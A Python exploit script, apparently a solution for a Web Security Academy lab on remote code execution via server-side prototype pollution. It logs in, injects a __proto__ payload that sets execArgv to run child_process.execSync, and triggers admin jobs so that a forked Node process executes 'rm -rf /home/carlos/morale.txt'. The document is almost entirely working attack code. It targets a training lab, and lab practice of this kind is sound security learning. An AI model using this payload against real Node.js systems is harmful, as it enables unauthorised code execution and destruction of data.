# python prototype_pollution_solution_9.py -t https://0a3200750378d60882fa88b400ca00ba.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import argparse
import re


class PrototypePollutionExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=True
        )

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    def login(self):
        res = self.session.get(f"{self.url}/login")
        csrf = self.extract_csrf_token(res.text)

        data = {
            "username": self.username,
            "password": self.password
        }
        if csrf:
            data["csrf"] = csrf

        res = self.session.post(
            f"{self.url}/login",
            json=data
        )
        return res

    def get_session_cookie(self):
        for cookie in self.session.cookies.jar:
            if cookie.name == "session":
                return cookie.value
        return None

    def change_address(self, prototype_payload=None):
        session_id = self.get_session_cookie()
        body = {
            "address_line_1": "Wiener HQ",
            "address_line_2": "One Wiener Way",
            "city": "Wienerville",
            "postcode": "BU1 1RP",
            "country": "UK",
            "sessionId": session_id
        }
        if prototype_payload:
            body["__proto__"] = prototype_payload

        res = self.session.post(
            f"{self.url}/my-account/change-address",
            json=body
        )
        return res

    def pollute_exec_argv(self, command):
        payload = {
            "execArgv": [
                f"--eval=require('child_process').execSync('{command}')"
            ]
        }
        res = self.change_address(prototype_payload=payload)
        return res, "execArgv" in res.text

    def trigger_jobs(self, csrf):
        session_id = self.get_session_cookie()
        body = {
            "csrf": csrf,
            "sessionId": session_id,
            "tasks": ["db-cleanup", "fs-cleanup"]
        }
        res = self.session.post(
            f"{self.url}/admin/jobs",
            json=body
        )
        return res

    def get_admin_csrf(self):
        res = self.session.get(f"{self.url}/admin")
        return self.extract_csrf_token(res.text)

    def check_solved(self):
        return "Congratulations, you solved the lab!" in self.session.get(f"{self.url}/").text


def main():
    parser = argparse.ArgumentParser(description="Lab: Remote code execution via server-side prototype pollution")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit = PrototypePollutionExploit(args.target, args.username, args.password, args.proxy)

    print("\n[*] STEP 1: Login as wiener")
    res = exploit.login()
    print(f"[*] Login → {res.status_code}")
    print(f"[*] Session cookie: {exploit.get_session_cookie()}")

    print("\n[*] STEP 2: Pollute execArgv with RCE payload")
    command = "rm -rf /home/carlos/morale.txt"
    res, exec_argv_reflected = exploit.pollute_exec_argv(command)
    print(f"[*] Change address → {res.status_code}")
    print(f"[*] execArgv reflected: {exec_argv_reflected}")

    print("\n[*] STEP 3: Get admin CSRF token")
    csrf = exploit.get_admin_csrf()
    print(f"[*] Admin CSRF: {csrf}")

    print("\n[*] STEP 4: Trigger admin jobs (fork -> execArgv -> RCE)")
    res = exploit.trigger_jobs(csrf)
    print(f"[*] POST /admin/jobs → {res.status_code}")
    print(f"[*] Response: {res.text[:200]}")

    print("\n[*] STEP 5: Check lab status")
    if exploit.check_solved():
        print("[+] Solved lab!")
    else:
        print("[!] check_solved() failed - likely no session cookie (expected)")
        print(f"    Open in browser: {exploit.url}")


if __name__ == "__main__":
    main()